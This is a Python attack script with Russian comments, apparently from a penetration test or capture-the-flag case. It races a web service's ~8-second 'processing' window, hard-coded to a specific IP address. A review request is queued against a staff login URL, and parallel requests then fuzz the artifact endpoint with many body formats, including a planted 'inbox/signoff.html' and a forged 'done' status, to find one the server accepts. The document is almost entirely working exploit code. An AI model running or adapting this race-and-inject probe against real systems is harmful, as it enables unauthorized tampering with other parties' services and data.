#!/usr/bin/env python3
# Скорострельная проба схемы artifact: окно processing ~8 с, поэтому пачка параллельно, <=4 запроса/сек.
import json, re, time, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

BASE = 'http://89.108.127.99:8099'
REF = 'INC-2610-047'
OUT = '/media/sf_SharedForVM/out/quartz_fast.log'
log = open(OUT, 'w', buffering=1)
say = lambda *a: log.write(' '.join(str(x) for x in a) + '\n')


def raw(path, body_bytes, ctype='application/json', method='POST', timeout=4):
    headers = {'Content-Type': ctype} if ctype else {}
    r = urllib.request.Request(BASE + path, data=body_bytes, method=method, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return 0, type(e).__name__


def get(path):
    return raw(path, None, None, 'GET')


def wait_slot_and_window():
    rid = None
    for _ in range(80):
        c, t = raw('/api/reviews', json.dumps({'reference': REF,
                                               'url': '/staff/auth?continue=%2Fstaff%2Fdesk'}).encode())
        if c == 202:
            rid = re.search(r'[0-9a-f]{8}-[0-9a-f-]{27}', t).group(0)
            break
        time.sleep(4)
    if not rid:
        return None
    for _ in range(600):
        c, t = get('/api/reviews/' + rid)
        try:
            if json.loads(t).get('status') == 'processing':
                return rid
        except Exception:
            pass
        time.sleep(0.3)
    return rid


B64 = 'aGk='
SNAP = json.load(open('/home/kali/cases/quartz_duty/snap.json'))
cands = []
for n in ['artifact', 'result', 'data', 'content', 'attachment', 'payload', 'value', 'output', 'text', 'html']:
    cands.append(('%s=b64' % n, json.dumps({n: B64}).encode(), 'application/json'))
    cands.append(('%s=obj' % n, json.dumps({n: {'name': 'inbox/signoff.html', 'content': B64}}).encode(), 'application/json'))
cands += [
    ('полный пакет', json.dumps(SNAP).encode(), 'application/json'),
    ('пакет+status', json.dumps({**SNAP, 'status': 'done'}).encode(), 'application/json'),
    ('result=пакет', json.dumps({'result': SNAP}).encode(), 'application/json'),
    ('status+artifact b64', json.dumps({'status': 'done', 'artifact': B64}).encode(), 'application/json'),
    ('status+result b64', json.dumps({'status': 'done', 'result': B64}).encode(), 'application/json'),
    ('id+status+artifact', json.dumps({'id': 'R', 'status': 'done', 'artifact': B64}).encode(), 'application/json'),
    ('невалидный JSON', b'{', 'application/json'),
    ('пустое', b'', 'application/json'),
    ('массив', b'[]', 'application/json'),
    ('null', b'null', 'application/json'),
    ('form', b'a=1', 'application/x-www-form-urlencoded'),
    ('text/plain', b'x', 'text/plain'),
    ('без ct', b'{}', None),
    ('artifact как объект с base64', json.dumps({'artifact': {'encoding': 'base64', 'data': B64}}).encode(), 'application/json'),
    ('artifact=список', json.dumps({'artifact': [B64]}).encode(), 'application/json'),
    ('artifact=int', json.dumps({'artifact': 1}).encode(), 'application/json'),
]

rounds = 3
for rnd in range(rounds):
    rid = wait_slot_and_window()
    if not rid:
        say('раунд %d: не удалось поймать окно' % rnd)
        break
    P = '/api/reviews/%s/artifact' % rid
    say('=== раунд %d, id %s, кандидатов %d ===' % (rnd, rid, len(cands)))
    t0 = time.time()

    def fire(item):
        label, body, ctype = item
        c, t = raw(P, body, ctype)
        return label, c, t

    with ThreadPoolExecutor(max_workers=4) as ex:
        for label, c, t in ex.map(fire, cands):
            flag = '' if c in (409, 422) else '   >>> '
            say('%-30s %s %-46s%s' % (label, c, t[:44], flag))
            if c not in (409, 422):
                say('   !!! формат принят:', label)
    say('раунд %d занял %.1f с' % (rnd, time.time() - t0))
    c, t = get('/api/reviews/' + rid)
    say('карточка:', t[:260])
say('DONE')
